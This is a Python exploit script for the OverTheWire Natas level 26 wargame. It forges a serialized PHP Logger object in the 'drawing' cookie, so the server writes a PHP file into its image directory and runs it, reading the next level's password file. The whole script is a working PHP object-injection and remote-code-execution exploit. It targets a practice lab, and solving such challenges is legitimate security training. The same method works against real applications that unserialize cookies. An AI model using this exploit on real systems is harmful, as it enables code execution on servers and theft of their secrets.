import requests
import base64

URL = "http://natas26.natas.labs.overthewire.org"
AUTH = ("natas26", "<password>")

LOG_FILE = "img/exploit.php"
INIT_MSG = ""
EXIT_MSG = "<?php readfile('/etc/natas_webpass/natas27'); ?>"

serialized = (
    'O:6:"Logger":3:{'
    f's:15:"\x00Logger\x00logFile";s:{len(LOG_FILE)}:"{LOG_FILE}";'
    f's:15:"\x00Logger\x00initMsg";s:{len(INIT_MSG)}:"{INIT_MSG}";'
    f's:15:"\x00Logger\x00exitMsg";s:{len(EXIT_MSG)}:"{EXIT_MSG}";'
    '}'
)
cookie = base64.b64encode(serialized.encode('latin-1')).decode() # null bytes preserved

def get_password():
    # poison logs exitMsg
    requests.get(url=URL, auth=AUTH, cookies={"drawing": cookie})
    
    # execute injected php script
    response = requests.get(url=f"{URL}/{LOG_FILE}", auth=AUTH)
    print(response.text)

get_password()